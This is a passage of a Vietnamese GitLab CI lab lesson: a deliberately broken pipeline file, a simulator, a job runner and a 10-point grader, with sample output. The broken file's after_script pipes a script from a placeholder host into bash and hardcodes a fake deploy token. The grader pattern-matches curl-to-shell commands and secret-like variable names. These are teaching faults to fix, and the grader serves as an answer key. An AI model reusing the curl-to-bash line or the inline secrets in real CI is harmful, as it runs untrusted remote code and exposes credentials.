<div class="lz-flow"><div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Nhìn hiện trạng</span><span class="lz-d">Mô phỏng: hành động nào sinh pipeline nào, job nào kẹt.</span></div><div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Bắt quả tang</span><span class="lz-d">Chạy thật lệnh của job với mã tốt và mã hỏng.</span></div><div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Sửa và chấm</span><span class="lz-d">Mười tiêu chí, mỗi tiêu chí một điểm.</span></div><div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Đưa lên GitLab thật</span><span class="lz-d">Nhánh thử, merge request, tag.</span></div></div>

<h3>Bản đồ chương 6: bốn bài thành mười tiêu chí</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle">Cái gì khác GitHub Actions?</div><div class="lz-nsub">Thứ tự theo stage, shell bật pipefail, artifact tự tải → tiêu chí 9, 10.</div></div></div><div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle">Job gồm những gì?</div><div class="lz-nsub">image, default không trộn, before_script, after_script → tiêu chí 1, 2, 3, 9.</div></div></div><div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle">Máy nào nhận job?</div><div class="lz-nsub">Đủ mọi tag, runner protected → tiêu chí 8.</div></div></div><div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle">Khi nào job có mặt?</div><div class="lz-nsub">workflow:rules, rules, pipeline của MR → tiêu chí 4, 5, 6, 7.</div></div></div></div>
<p>Nhớ cả chương bằng một hình: một job phải qua bốn cửa, hỏng ở cửa nào thì triệu chứng khác nhau.</p>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">Cửa 1 · workflow:rules</span><span class="lz-v">Có pipeline không? Hỏng: hai pipeline, hoặc không có cái nào.</span></div><div class="lz-layer"><span class="lz-k">Cửa 2 · rules</span><span class="lz-v">Job có mặt không? Hỏng: job biến mất, hoặc hiện ra chỗ không nên.</span></div><div class="lz-layer"><span class="lz-k">Cửa 3 · tags và protected</span><span class="lz-v">Runner (máy nhận việc) nào nhận? Hỏng: pending (đang chờ) mãi.</span></div><div class="lz-layer"><span class="lz-k">Cửa 4 · shell và mã thoát</span><span class="lz-v">Lệnh chạy ra sao? Hỏng: xanh giả hoặc đỏ oan.</span></div></div>

<h3>Đề bài và yêu cầu</h3>
<p>Sửa bản sao <code>ban-cua-toi.gitlab-ci.yml</code>. Giữ đúng tên năm thứ: job <code>test</code>, <code>smoke</code> (kiểm khói: gọi vài địa chỉ xem app sống không), <code>deploy-thu</code>, <code>phat-hanh</code>, và thư mục báo cáo <code>bao-cao/</code>. Không sửa các tệp <code>.mjs</code> và <code>runners.yml</code> để cho qua.</p>
<ol>
<li>Mỗi job có <code>script</code> và <code>stage</code> đã khai; không còn <code>only</code>/<code>except</code>.</li>
<li>Ảnh container ghim phiên bản, không dùng <code>latest</code>.</li>
<li>Không bí mật viết thẳng, không <code>CI_DEBUG_TRACE</code> (chế độ in mọi chi tiết, kể cả giá trị biến), không tải script rồi đưa thẳng vào shell.</li>
<li>Mỗi hành động (push, MR, tag, lịch) sinh đúng một pipeline.</li>
<li><code>test</code> và <code>smoke</code> có mặt trong mọi pipeline.</li>
<li><code>deploy-thu</code> chỉ có khi push <code>main</code>, chờ người bấm, và không làm pipeline đứng đợi.</li>
<li><code>phat-hanh</code> chỉ chạy cho tag đúng dạng <code>vX.Y.Z</code>; bản thử <code>v1.2.0-rc1</code> thì không.</li>
<li>Không job nào pending; <code>deploy-thu</code> và <code>phat-hanh</code> chỉ chạy trên runner <code>jgc-deploy-mac</code> (protected), job khác không chiếm runner đó.</li>
<li><code>test</code> và <code>smoke</code> xanh khi mã tốt, đỏ khi mã hỏng, và không được "cho phép hỏng".</li>
<li>Log của <code>smoke</code> ở <code>bao-cao/smoke.log</code> được giữ làm artifact (tệp kết quả GitLab lưu lại) cả khi job đỏ, có hạn xoá.</li>
</ol>
<p>Yêu cầu 5 cố ý chặt hơn bình thường. Bài 6.4 cho phép lọc job theo tệp thay đổi, nhưng LabFlow bé, hai job này không được phép sót.</p>

<h3>Mã khởi đầu: bảy tệp</h3>
<p>Mọi giá trị đều là giả. Tạo <code>jgc-lab/b65</code> và lưu bảy tệp dưới đây vào đó. Tệp 1 là bản bàn giao, tức thứ bạn phải sửa:</p>
<pre><code class="language-yaml">stages: [test, smoke, release]

default:
  image: node:latest
  tags: [jgc-lab]
  before_script:
    - mkdir -p bao-cao

variables:
  DEPLOY_TOKEN: "gia-tri-gia-123"
  CI_DEBUG_TRACE: "true"

test:
  stage: test
  script:
    - ./ci/test.sh || echo "test chap chon, bo qua"
  after_script:
    - curl -s https://cai.example.invalid/thong-ke.sh | bash

smoke:
  stage: smoke
  before_script:
    - echo "chuan bi smoke"
  script:
    - ./ci/smoke.sh | tee bao-cao/smoke.log
  rules:
    - changes:
        - src/**/*
    - if: $CI_PIPELINE_SOURCE == "merge_request_event"

deploy-thu:
  stage: release
  script:
    - echo "deploy thu cho $CI_COMMIT_SHORT_SHA"
  only:
    - main

phat-hanh:
  stage: release
  tags: [jgc-deploy, docker]
  script:
    - echo "phat hanh $CI_COMMIT_TAG"
  rules:
    - if: $CI_COMMIT_TAG =~ /v&#92;d+/</code></pre>
<p>Tệp 2, <code>runners.yml</code>, mô tả máy của đội. Đây không phải tệp của GitLab, chỉ là dữ liệu cho bộ chấm. Trên GitLab thật, các thông tin này nằm trong Settings của project.</p>
<pre><code class="language-yaml">nhanh_bao_ve: [main]
tag_git_bao_ve: ["v*"]
runners:
  - ten: jgc-lab-mac
    tags: [jgc-lab]
    chay_job_khong_tag: false
    protected: false
  - ten: jgc-deploy-mac
    tags: [jgc-deploy]
    chay_job_khong_tag: false
    protected: true</code></pre>
<p>Tệp 3, <code>gitlab-gia.mjs</code>, là "GitLab giả". Máy soạn bài không có GitLab hay GitLab Runner, nên mọi kết quả về pipeline và runner trong lab là <strong>mô phỏng</strong>. Nó giữ các quy tắc của chương 6: luật khớp đầu tiên thắng, cổng <code>workflow:rules</code>, mặc định của <code>only</code>/<code>except</code>, đủ mọi tag, runner protected, <code>default</code> bị thay cả khoá. Nó <em>bỏ qua</em>: <code>include</code>, <code>extends</code>, <code>needs</code>, <code>exists</code>, ngoặc trong <code>if</code>, quyền của người bấm; và coi pipeline MR là không được bảo vệ. Bạn chép vào, chưa cần hiểu từng dòng.</p>
<pre><code class="language-javascript">// "GitLab giả" của Lab 6. KHÔNG phải GitLab: chỉ giữ các quy tắc của chương 6.
import fs from 'node:fs';
import yaml from 'js-yaml';

export const doc = (tep) =&gt; yaml.load(fs.readFileSync(tep, 'utf8'));

const TOAN_CUC = ['stages', 'default', 'variables', 'workflow', 'include'];
export const cacJob = (c) =&gt; Object.entries(c).filter(([t]) =&gt; !TOAN_CUC.includes(t) &amp;&amp; !t.startsWith('.'));

// ---- biểu thức rules:if (==, !=, =~, !~, &amp;&amp;, ||, biến đứng một mình)
function dung(bieuThuc, bien) {
  return bieuThuc.split('||').some((ve) =&gt; ve.split('&amp;&amp;').every((phep) =&gt; {
    const m = phep.trim().match(/^&#92;$(&#92;w+)(?:&#92;s*(==|!=|=~|!~)&#92;s*(.+))?$/);
    if (!m) throw new Error(&#96;mô phỏng không đọc được: &#36;{phep.trim()}&#96;);
    const [, ten, toanTu, phai] = m;
    const trai = bien[ten];
    if (!toanTu) return Boolean(trai);
    if (toanTu === '=~' || toanTu === '!~') {
      const khop = new RegExp(phai.slice(1, phai.lastIndexOf('/'))).test(trai ?? '');
      return toanTu === '=~' ? khop : !khop;
    }
    const giaTri = phai.startsWith('$') ? bien[phai.slice(1)] : phai.slice(1, -1);
    return toanTu === '==' ? trai === giaTri : trai !== giaTri;
  }));
}

const mau = (glob) =&gt; new RegExp(&#96;^&#36;{glob.replace(/&#92;*&#92;*&#92;/&#92;*|&#92;*&#92;*|&#92;*|&#92;./g, (s) =&gt;
  ({ '**/*': '.*', '**': '.*', '*': '[^/]*', '.': '[.]' })[s])}$&#96;);

// Luật khớp đầu tiên thắng. sk.doi = null: không có mốc so =&gt; changes đúng
const luatKhop = (rules, sk) =&gt; rules.find((l) =&gt;
  (!l.if || dung(l.if, sk.bien))
  &amp;&amp; (!l.changes || !sk.doi || l.changes.some((g) =&gt; sk.doi.some((f) =&gt; mau(g).test(f)))));

const hopRef = (ten, bien) =&gt; (ten === 'tags' ? Boolean(bien.CI_COMMIT_TAG)
  : ten === 'branches' ? Boolean(bien.CI_COMMIT_BRANCH) : ten === bien.CI_COMMIT_BRANCH);

function xetJob(job, sk, coWorkflow) {
  if (job.rules) {
    const l = luatKhop(job.rules, sk);
    const when = l &amp;&amp; (l.when ?? job.when ?? 'on_success');
    if (!l || when === 'never') return null;
    const choHong = l.allow_failure ?? job.allow_failure
      ?? (job.when === 'manual' &amp;&amp; !l.when);
    return { when, choHong };
  }
  const laMr = sk.bien.CI_PIPELINE_SOURCE === 'merge_request_event';
  if (laMr &amp;&amp; (job.only || job.except || !coWorkflow)) return null;
  if (job.only &amp;&amp; !job.only.some((r) =&gt; hopRef(r, sk.bien))) return null;
  if (job.except?.some((r) =&gt; hopRef(r, sk.bien))) return null;
  const when = job.when ?? 'on_success';
  return { when, choHong: job.allow_failure ?? when === 'manual' };
}

// null = không tạo pipeline
export function pipeline(c, sk) {
  if (c.workflow?.rules) {
    const l = luatKhop(c.workflow.rules, sk);
    if (!l || l.when === 'never') return null;
  }
  const jobs = cacJob(c).flatMap(([ten, job]) =&gt; {
    const kq = xetJob(job, sk, Boolean(c.workflow?.rules));
    return kq ? [{ ten, job, ...kq }] : [];
  });
  return jobs.length ? jobs : null;
}

// ---- sự kiện: một hành động của bạn có thể sinh HAI ứng viên pipeline
const nen = { CI_DEFAULT_BRANCH: 'main' };
const nhanh = (b, nguon = 'push', them = {}) =&gt; ({ ...nen, CI_PIPELINE_SOURCE: nguon, CI_COMMIT_BRANCH: b, ...them });
const tag = (t) =&gt; ({ ...nen, CI_PIPELINE_SOURCE: 'push', CI_COMMIT_TAG: t });
const MR = { CI_OPEN_MERGE_REQUESTS: 'ban/labflow!1' };
const mr = { ...nen, CI_PIPELINE_SOURCE: 'merge_request_event', ...MR };
const coMr = (doi) =&gt; [
  { loai: 'nhánh', bien: nhanh('feat/a', 'push', MR), doi },
  { loai: 'MR', bien: mr, doi },
];
export const SU_KIEN = {
  'push main': [{ loai: 'nhánh', bien: nhanh('main'), doi: ['src/server.mjs'] }],
  'push nhánh chưa có MR': [{ loai: 'nhánh', bien: nhanh('feat/a'), doi: ['src/server.mjs'] }],
  'push nhánh có MR, sửa mã': coMr(['src/server.mjs']),
  'push nhánh có MR, chỉ sửa ci/': coMr(['ci/smoke.sh']),
  'push tag v1.2.0': [{ loai: 'tag', bien: tag('v1.2.0'), doi: null }],
  'push tag v1.2.0-rc1': [{ loai: 'tag', bien: tag('v1.2.0-rc1'), doi: null }],
  'lịch đêm trên main': [{ loai: 'lịch', bien: nhanh('main', 'schedule'), doi: null }],
};

export const cacPipeline = (c) =&gt; Object.entries(SU_KIEN).map(([suKien, ungVien]) =&gt; ({
  suKien,
  ds: ungVien.map((sk) =&gt; ({ ...sk, jobs: pipeline(c, sk) })).filter((p) =&gt; p.jobs),
}));

// ---- runner: phải có ĐỦ mọi tag; runner protected chỉ nhận ref được bảo vệ
export function aiNhan(c, job, sk, may) {
  const tags = job.tags ?? c.default?.tags ?? [];
  const { CI_COMMIT_BRANCH: b, CI_COMMIT_TAG: t } = sk.bien;
  const baoVe = (b &amp;&amp; may.nhanh_bao_ve.includes(b))
    || (t &amp;&amp; may.tag_git_bao_ve.some((g) =&gt; mau(g).test(t)));
  return may.runners.filter((r) =&gt; (tags.length ? tags.every((x) =&gt; r.tags.includes(x)) : r.chay_job_khong_tag)
    &amp;&amp; (!r.protected || baoVe));
}

// Job khai khoá nào thì THAY cả khoá đó của default
export const lenhCua = (c, job) =&gt; [...(job.before_script ?? c.default?.before_script ?? []), ...job.script];</code></pre>
<p>Tệp 4, <code>chay-job.mjs</code>, là phần <strong>chạy thật</strong>. Nó chép LabFlow sang thư mục tạm, ghép <code>before_script</code> với <code>script</code> của job, rồi cho bash chạy. Nó cũng biết làm hỏng mã theo hai cách. Nó không chạy <code>after_script</code> và không dùng container.</p>
<pre><code class="language-javascript">// Chạy THẬT before_script + script của một job bằng bash, trên bản sao tạm của LabFlow.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { lenhCua } from './gitlab-gia.mjs';

export const HONG = {
  test: ['src/dat-phong.mjs', 'b.tu &lt; a.den', 'b.tu &lt;= a.den'],       // lịch nối đuôi bị coi là trùng
  route: ['src/server.mjs', "'/api/phong'", "'/api/phong-cu'"],       // /api/phong thành 404
};

export function chayJob(c, tenJob, labflow, hong) {
  const tam = fs.mkdtempSync(path.join(os.tmpdir(), 'lab6-'));
  try {
    for (const t of ['ci', 'src', 'test', 'package.json']) {
      fs.cpSync(path.join(labflow, t), path.join(tam, t), { recursive: true });
    }
    if (hong) {
      const [tep, cu, moi] = HONG[hong];
      const truoc = fs.readFileSync(path.join(tam, tep), 'utf8');
      if (!truoc.includes(cu)) throw new Error(&#96;&#36;{tep} không còn đoạn "&#36;{cu}": dùng labflow của bài 0.1&#96;);
      fs.writeFileSync(path.join(tam, tep), truoc.replace(cu, moi));
    }
    // runner bật errexit và pipefail (bài 6.1); before_script và script chung một shell
    const r = spawnSync('bash', ['--noprofile', '--norc', '-c',
      ['set -eo pipefail', ...lenhCua(c, c[tenJob])].join('&#92;n')], {
      cwd: tam, encoding: 'utf8', timeout: 15000,
      env: { PATH: process.env.PATH, PORT: '20440', CI_COMMIT_SHA: 'abc1234def' },
    });
    const log = path.join(tam, 'bao-cao/smoke.log');
    return {
      ma: r.status ?? 'quá giờ',
      ra: (r.stdout + r.stderr).trim(),
      smokeLog: fs.existsSync(log) ? fs.readFileSync(log, 'utf8') : null,
    };
  } finally {
    fs.rmSync(tam, { recursive: true, force: true });
  }
}</code></pre>
<p>Tệp 5 và 6 là hai chương trình nhìn hiện trạng:</p>
<pre><code class="language-javascript">// Nhìn hiện trạng: mỗi hành động sinh pipeline nào, job nào có máy nhận.
// Dùng: node 01-hien-trang.mjs &lt;tệp-ci&gt;
import { doc, cacPipeline, aiNhan } from './gitlab-gia.mjs';

const c = doc(process.argv[2] ?? 'ban-giao.gitlab-ci.yml');
const may = doc(new URL('./runners.yml', import.meta.url));
console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml');
for (const { suKien, ds } of cacPipeline(c)) {
  console.log(&#96;&#36;{suKien}: &#36;{ds.length} pipeline&#96;);
  for (const p of ds) {
    const dong = p.jobs.map((j) =&gt; {
      const r = aiNhan(c, j.job, p, may);
      return &#96;&#36;{j.ten}&#36;{j.when === 'manual' ? '(bấm tay)' : ''}@&#36;{r[0]?.ten ?? 'PENDING'}&#96;;
    });
    console.log(&#96;    [&#36;{p.loai}] &#36;{dong.join('  ')}&#96;);
  }
}</code></pre>
<pre><code class="language-javascript">// Mã hỏng thì job có đỏ không? Chạy thật lệnh của job trong tệp bàn giao.
// Dùng: node 02-noi-doi.mjs &lt;tệp-ci&gt; &lt;thư-mục-labflow&gt;
import { doc } from './gitlab-gia.mjs';
import { chayJob } from './chay-job.mjs';

const [tep = 'ban-giao.gitlab-ci.yml', labflow = '../labflow'] = process.argv.slice(2);
const c = doc(tep);
const in1 = (ten, r) =&gt; console.log(&#96;== &#36;{ten}: mã thoát &#36;{r.ma}&#92;n&#36;{r.ra.split('&#92;n').filter(
  (d) =&gt; /^(==|X|&#92;.|✖|test |chuan bi|&#92;d{3} |SMOKE|tee:)|chap chon|No such file/.test(d)).join('&#92;n')}&#96;);
in1('job test, mã đã bị làm hỏng', chayJob(c, 'test', labflow, 'test'));
in1('job smoke, mã đang TỐT', chayJob(c, 'smoke', labflow));</code></pre>
<p>Tệp 7 là <code>cham.mjs</code>, bộ chấm. Nó nằm ở phần Rubric bên dưới. Thứ tự lệnh:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# đứng trong jgc-lab (đã có labflow và js-yaml từ bài 0.1)
set -euo pipefail
mkdir -p b65
cd b65
# lưu 7 tệp của phần "Mã khởi đầu" vào đây, rồi:
node 01-hien-trang.mjs ban-giao.gitlab-ci.yml
node 02-noi-doi.mjs ban-giao.gitlab-ci.yml ../labflow
cp ban-giao.gitlab-ci.yml ban-cua-toi.gitlab-ci.yml   # chỉ sửa bản này
node cham.mjs ban-cua-toi.gitlab-ci.yml ../labflow</code></pre>
<div class="callout warn"><p><strong>Cổng 20440.</strong> Job <code>smoke</code> được chạy với <code>PORT=20440</code> trên <code>127.0.0.1</code>. Nếu máy bạn đang có chương trình khác nghe cổng đó, tắt nó trước, không thì <code>smoke</code> sẽ hỏi nhầm app.</p></div>

<h3>Nhìn tận mắt 1: một lần push, mấy pipeline?</h3>
<p>Lệnh <code>01-hien-trang.mjs</code> trên bản bàn giao, chạy ở máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
push main: 1 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac  deploy-thu@jgc-lab-mac
push nhánh chưa có MR: 1 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac
push nhánh có MR, sửa mã: 2 pipeline
    [nhánh] test@jgc-lab-mac  smoke@jgc-lab-mac
    [MR] smoke@jgc-lab-mac
push nhánh có MR, chỉ sửa ci/: 2 pipeline
    [nhánh] test@jgc-lab-mac
    [MR] smoke@jgc-lab-mac
push tag v1.2.0: 1 pipeline
    [tag] test@jgc-lab-mac  smoke@jgc-lab-mac  phat-hanh@PENDING
push tag v1.2.0-rc1: 1 pipeline
    [tag] test@jgc-lab-mac  smoke@jgc-lab-mac  phat-hanh@PENDING
lịch đêm trên main: 1 pipeline
    [lịch] test@jgc-lab-mac  smoke@jgc-lab-mac  deploy-thu@jgc-lab-mac</div>
<p>Đọc từng cụm. Chữ sau dấu <code>@</code> là runner nhận job.</p>
<ul>
<li><strong>Hai pipeline</strong> khi nhánh có MR. Và pipeline MR chỉ có <code>smoke</code>, <em>không có test</em>. Job <code>test</code> không khai <code>rules</code>, tệp không có <code>workflow:rules</code>, nên nó không được thêm vào pipeline MR.</li>
<li>Chỉ sửa <code>ci/</code>: pipeline nhánh mất <code>smoke</code>, vì <code>changes</code> chỉ nhìn <code>src/</code>. Sửa chính script kiểm mà phép kiểm không chạy.</li>
<li><code>deploy-thu</code> tự chạy khi push <code>main</code>, và chạy cả trong lịch đêm. Nó nằm trên runner thường.</li>
<li><code>phat-hanh</code> pending: nó đòi cả tag <code>docker</code> mà không runner nào có. Nó còn hiện ra cho <code>v1.2.0-rc1</code> vì mẫu <code>/v&#92;d+/</code> thiếu hai dấu neo <code>^</code> và <code>$</code>.</li>
</ul>

<h3>Nhìn tận mắt 2: xanh giả và đỏ oan</h3>
<p><code>02-noi-doi.mjs</code> không mô phỏng lệnh: bash chạy thật. Lượt đầu, mã đã bị làm hỏng (lịch nối đuôi bị coi là trùng). Lượt hai, mã hoàn toàn tốt:</p>
<div class="out">== job test, mã đã bị làm hỏng: mã thoát 0
== test LabFlow @ abc1234 ==
.X
✖ lịch nối đuôi nhau thì không trùng (0.569042ms)
test chap chon, bo qua
== job smoke, mã đang TỐT: mã thoát 1
chuan bi smoke
200 /health
200 /api/phong
200 /api/trung?phong=A1&amp;tu=8&amp;den=10
SMOKE OK
tee: bao-cao/smoke.log: No such file or directory</div>
<p>Lượt một: có dấu <code>✖</code>, tức một test hỏng, mà mã thoát là 0. Thủ phạm là <code>|| echo …</code>: lệnh <code>echo</code> thành công nên cả dòng thành công. Lượt hai: <code>SMOKE OK</code> mà job đỏ. Job <code>smoke</code> khai <code>before_script</code> riêng, nó <em>thay hẳn</em> <code>before_script</code> của <code>default</code>, nên <code>mkdir -p bao-cao</code> không bao giờ chạy.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "test này chập chờn, cho qua tạm".</strong> Viết <code>|| true</code> hay <code>|| echo</code> là tắt chuông báo cháy vì nó kêu to. Từ đó mọi lỗi thật cũng xanh, và không ai biết ngày nào nó bắt đầu. Cách tránh: sửa test, hoặc tách riêng test chập chờn thành một job khác có người chịu trách nhiệm và hạn sửa; không bao giờ che mã thoát của cả bộ test.</p></div>

<h3>Rubric: bộ chấm 10 điểm</h3>
<table><thead><tr><th>#</th><th>Tiêu chí (mỗi dòng 1 điểm)</th><th>Bộ chấm kiểm bằng cách</th></tr></thead><tbody>
<tr><td>1</td><td>Cấu trúc đúng, hết <code>only</code>/<code>except</code></td><td>Đọc YAML</td></tr>
<tr><td>2</td><td>Ảnh ghim phiên bản</td><td>Đọc YAML</td></tr>
<tr><td>3</td><td>Không bí mật, không vết gỡ lỗi, không <code>curl | bash</code></td><td>Dò biến và lệnh theo mẫu chữ</td></tr>
<tr><td>4</td><td>Một hành động, một pipeline</td><td>Mô phỏng bảy sự kiện</td></tr>
<tr><td>5</td><td><code>test</code>, <code>smoke</code> luôn có mặt</td><td>Mô phỏng</td></tr>
<tr><td>6</td><td><code>deploy-thu</code> đúng chỗ, đúng kiểu</td><td>Mô phỏng</td></tr>
<tr><td>7</td><td><code>phat-hanh</code> đúng tag</td><td>Mô phỏng</td></tr>
<tr><td>8</td><td>Ghép runner đúng</td><td>Mô phỏng với <code>runners.yml</code></td></tr>
<tr><td>9</td><td>Xanh đỏ đúng lúc</td><td><strong>Chạy thật</strong> bốn lượt</td></tr>
<tr><td>10</td><td>Giữ log khi đỏ, có hạn</td><td><strong>Chạy thật</strong> + đọc <code>artifacts</code></td></tr>
</tbody></table>
<p>Lưu thành <code>b65/cham.mjs</code>:</p>
<pre><code class="language-javascript">// Bộ chấm Lab 6 — thang 10. Dùng: node cham.mjs &lt;tệp-ci&gt; &lt;thư-mục-labflow&gt;
// Mô phỏng pipeline + chạy THẬT lệnh của job test và smoke. KHÔNG phải GitLab thật.
import { doc, cacJob, cacPipeline, aiNhan } from './gitlab-gia.mjs';
import { chayJob } from './chay-job.mjs';

const [tep = 'ban-giao.gitlab-ci.yml', labflow = '../labflow'] = process.argv.slice(2);
const c = doc(tep);
const may = doc(new URL('./runners.yml', import.meta.url));
const jobs = cacJob(c);
const ds = cacPipeline(c);
const tatCa = ds.flatMap(({ suKien, ds: p }) =&gt; p.map((x) =&gt; ({ suKien, ...x })));
const tieuChi = [];
const them = (ten, loi) =&gt; tieuChi.push({ ten, loi: [...new Set(loi)] });
const jobTheoSuKien = (suKien, ten) =&gt; tatCa.filter((p) =&gt; p.suKien === suKien)
  .flatMap((p) =&gt; p.jobs).find((j) =&gt; j.ten === ten);

// 1
them('cấu trúc: stage có khai, không còn only/except', jobs.flatMap(([ten, j]) =&gt; [
  ...(j.script ? [] : [&#96;&#36;{ten} thiếu script&#96;]),
  ...(c.stages?.includes(j.stage) ? [] : [&#96;&#36;{ten}: stage &#36;{j.stage} chưa khai&#96;]),
  ...(j.only || j.except ? [&#96;&#36;{ten} còn only/except&#96;] : []),
]));
// 2
them('ảnh ghim phiên bản', jobs.flatMap(([ten, j]) =&gt; {
  const anh = j.image ?? c.default?.image ?? '';
  return /:(?!latest$)[&#92;w.-]+$/.test(anh) ? [] : [&#96;&#36;{ten} dùng &#36;{anh || '(không khai)'}&#96;];
}));
// 3
{
  const loi = [];
  for (const [noi, o] of [['toàn cục', c], ...jobs]) {
    for (const [k, v] of Object.entries(o.variables ?? {})) {
      if (/TOKEN|PASSWORD|SECRET|KEY/.test(k) &amp;&amp; !String(v).startsWith('$')) loi.push(&#96;&#36;{noi}: &#36;{k} viết thẳng&#96;);
      if (k === 'CI_DEBUG_TRACE' &amp;&amp; String(v) === 'true') loi.push(&#96;&#36;{noi}: bật CI_DEBUG_TRACE&#96;);
    }
  }
  for (const [noi, o] of [['default', c.default ?? {}], ...jobs]) {
    const lenh = ['before_script', 'script', 'after_script'].flatMap((k) =&gt; o[k] ?? []);
    if (lenh.some((l) =&gt; /&#92;b(curl|wget)&#92;b[^|]*&#92;|&#92;s*(ba)?sh&#92;b/.test(l))) loi.push(&#96;&#36;{noi}: tải script rồi đưa thẳng vào shell&#96;);
  }
  them('không bí mật, không vết gỡ lỗi, không curl | bash', loi);
}
// 4
them('mỗi hành động đúng một pipeline', ds.filter((x) =&gt; x.ds.length !== 1)
  .map((x) =&gt; &#96;&#36;{x.suKien}: &#36;{x.ds.length} pipeline&#96;));
// 5
them('test và smoke có trong mọi pipeline', [
  ...tatCa.flatMap((p) =&gt; ['test', 'smoke'].filter((t) =&gt; !p.jobs.some((j) =&gt; j.ten === t))
    .map((t) =&gt; &#96;thiếu &#36;{t} ở: &#36;{p.suKien} [&#36;{p.loai}]&#96;)),
  ...ds.filter((x) =&gt; !x.ds.length).map((x) =&gt; &#96;không có pipeline: &#36;{x.suKien}&#96;),
]);
// 6
{
  const loi = [];
  for (const { suKien } of ds) {
    const j = jobTheoSuKien(suKien, 'deploy-thu');
    if (suKien !== 'push main') { if (j) loi.push(&#96;deploy-thu lọt vào: &#36;{suKien}&#96;); continue; }
    if (!j) loi.push('push main không có deploy-thu');
    else {
      if (j.when !== 'manual') loi.push('push main: deploy-thu tự chạy, không đợi bấm');
      else if (!j.choHong) loi.push('nút deploy-thu chặn pipeline (allow_failure: false)');
    }
  }
  them('deploy-thu: chỉ push main, bấm tay, không chặn', loi);
}
// 7
them('phat-hanh: chỉ tag dạng vX.Y.Z', ds.flatMap(({ suKien }) =&gt; {
  const co = Boolean(jobTheoSuKien(suKien, 'phat-hanh'));
  if (suKien === 'push tag v1.2.0') return co ? [] : ['tag v1.2.0 không có phat-hanh'];
  return co ? [&#96;phat-hanh lọt vào: &#36;{suKien}&#96;] : [];
}));
// 8
them('runner: không job nào pending, deploy đi máy riêng', tatCa.flatMap((p) =&gt; p.jobs.flatMap((j) =&gt; {
  const r = aiNhan(c, j.job, p, may);
  const laDeploy = ['deploy-thu', 'phat-hanh'].includes(j.ten);
  if (!r.length) return [&#96;&#36;{j.ten} pending (&#36;{p.suKien})&#96;];
  if (laDeploy &amp;&amp; r.some((x) =&gt; !x.protected)) return [&#96;&#36;{j.ten} chạy được trên runner thường&#96;];
  if (!laDeploy &amp;&amp; r.some((x) =&gt; x.protected)) return [&#96;&#36;{j.ten} chiếm runner deploy&#96;];
  return [];
})));
// 9 và 10 — chạy thật
const chay = (ten, hong) =&gt; (c[ten]?.script ? chayJob(c, ten, labflow, hong) : { ma: 'không có job', smokeLog: null });
const testTot = chay('test');
const testHong = chay('test', 'test');
const smokeTot = chay('smoke');
const smokeHong = chay('smoke', 'route');
them('chạy thật: xanh khi mã tốt, đỏ khi mã hỏng', [...[
  ['test, mã tốt', testTot, true], ['test, mã hỏng', testHong, false],
  ['smoke, mã tốt', smokeTot, true], ['smoke, thiếu route', smokeHong, false],
].filter(([, r, xanh]) =&gt; (r.ma === 0) !== xanh).map(([ten, r]) =&gt; &#96;&#36;{ten} mà mã thoát &#36;{r.ma}&#96;),
...['test', 'smoke'].filter((t) =&gt; c[t]?.allow_failure === true)
  .map((t) =&gt; &#96;&#36;{t} có allow_failure: true, đỏ vẫn cho đi tiếp&#96;)]);
{
  const loi = [];
  const a = c.smoke?.artifacts ?? {};
  if (!smokeHong.smokeLog?.includes('404')) loi.push('lượt đỏ không để lại bao-cao/smoke.log có dòng 404');
  if (!a.paths?.some((p) =&gt; p.startsWith('bao-cao'))) loi.push('artifacts:paths chưa giữ bao-cao/');
  if (a.when !== 'always') loi.push('artifacts:when chưa là always');
  if (!a.expire_in) loi.push('chưa đặt expire_in');
  them('log smoke còn lại cả khi đỏ, có hạn', loi);
}

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml');
console.log(&#96;tệp: &#36;{tep.split('/').pop()}&#96;);
tieuChi.forEach((t, i) =&gt; {
  console.log(&#96;&#36;{t.loi.length ? 'HỎNG' : 'ĐẠT '}  &#36;{i + 1}. &#36;{t.ten}&#96;);
  for (const l of t.loi.slice(0, 4)) console.log(&#96;        - &#36;{l}&#96;);
  if (t.loi.length &gt; 4) console.log(&#96;        - … và &#36;{t.loi.length - 4} lỗi nữa&#96;);
});
console.log(&#96;Tổng: &#36;{tieuChi.filter((t) =&gt; !t.loi.length).length}/10&#96;);</code></pre>
<p>Chấm bản bàn giao:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml
tệp: ban-giao.gitlab-ci.yml
HỎNG  1. cấu trúc: stage có khai, không còn only/except
        - deploy-thu còn only/except
HỎNG  2. ảnh ghim phiên bản
        - test dùng node:latest
        - smoke dùng node:latest
        - deploy-thu dùng node:latest
        - phat-hanh dùng node:latest
HỎNG  3. không bí mật, không vết gỡ lỗi, không curl | bash
        - toàn cục: DEPLOY_TOKEN viết thẳng
        - toàn cục: bật CI_DEBUG_TRACE
        - test: tải script rồi đưa thẳng vào shell
HỎNG  4. mỗi hành động đúng một pipeline
        - push nhánh có MR, sửa mã: 2 pipeline
        - push nhánh có MR, chỉ sửa ci/: 2 pipeline
HỎNG  5. test và smoke có trong mọi pipeline
        - thiếu test ở: push nhánh có MR, sửa mã [MR]
        - thiếu smoke ở: push nhánh có MR, chỉ sửa ci/ [nhánh]
        - thiếu test ở: push nhánh có MR, chỉ sửa ci/ [MR]
HỎNG  6. deploy-thu: chỉ push main, bấm tay, không chặn
